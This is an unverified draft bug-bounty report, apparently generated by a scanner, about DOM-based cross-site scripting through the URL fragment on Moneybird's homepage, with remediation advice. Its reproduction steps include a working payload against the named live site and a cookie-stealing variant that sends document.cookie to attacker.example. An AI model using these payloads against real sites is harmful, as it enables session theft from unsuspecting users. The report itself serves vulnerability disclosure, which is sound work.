# DOM-Based Cross-Site Scripting (XSS) via URL Fragment

**Severity:** medium | **CVSS:** 6.1 | CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:C/C:L/I:L/A:N
**CWE:** CWE-79 (Improper Neutralization of Input During Web Page Generation)
**OWASP:** A03:2021 — Injection
**Platform:** HackerOne | **Program:** Moneybird
**Scanner Confidence:** medium (dom-sink detection, needs manual browser verification)

> ⚠️ **DRAFT — VERIFY BEFORE SUBMITTING**
> SecBot detected this via Playwright dom-sink instrumentation (payload reached 2 innerHTML
> sinks). The alert firing was not directly confirmed. Open the reproduction URL in a
> browser and confirm the alert/execution before submitting.

## Description

The homepage at `www.moneybird.com` passes URL fragment content to `innerHTML` without
sanitization. An attacker can craft a URL with a malicious payload in the fragment and
deliver it via email, chat, or social media. When a victim visits the link, the payload
executes in their browser in the context of moneybird.com.

SecBot detected the payload reaching **two separate innerHTML sinks** during crawl.
Detection method: Playwright DOM instrumentation (the payload `secbot-xss-37` was observed
being assigned to `element.innerHTML`).

## Steps to Reproduce

1. Open a fresh browser window (no Moneybird session required)
2. Navigate to this URL:
   ```
   https://www.moneybird.com/#<img src=x onerror=alert(document.domain)>
   ```
3. If vulnerable: an alert dialog fires showing `www.moneybird.com`
4. For a more impactful PoC (cookie exfiltration):
   ```
   https://www.moneybird.com/#<img src=x onerror=fetch(`https://attacker.example/x?c=${encodeURIComponent(document.cookie)}`)>
   ```

**Note:** This is DOM-based XSS — the fragment (`#`) is never sent to the server,
so curl cannot reproduce it. Browser-only verification required.

## Impact

An attacker who tricks a Moneybird user into clicking the crafted URL can:
- Execute arbitrary JavaScript in the victim's browser on the moneybird.com origin
- Read any cookies not protected by HttpOnly (e.g., session tokens set on the marketing site)
- Phish for credentials by injecting a fake login form on the official domain
- Redirect the user to an attacker-controlled site

If the marketing domain shares cookies with app.moneybird.com (verify via Set-Cookie Domain
attribute), the impact extends to the main application session.

## Affected URLs

- https://www.moneybird.com/

## Suggested Fix

Identify all code paths that read `window.location.hash` (or `document.location.hash`)
and assign the value to `innerHTML`. Replace with one of:
- `element.textContent = value` — for plain text
- `element.innerHTML = DOMPurify.sanitize(value)` — for HTML content (add DOMPurify dependency)
- Rewrite the fragment-reading logic to use allowlisted values only

## CWE / References

- CWE-79: https://cwe.mitre.org/data/definitions/79.html
- OWASP DOM XSS: https://owasp.org/www-community/attacks/DOM_Based_XSS
- PortSwigger DOM XSS: https://portswigger.net/web-security/cross-site-scripting/dom-based
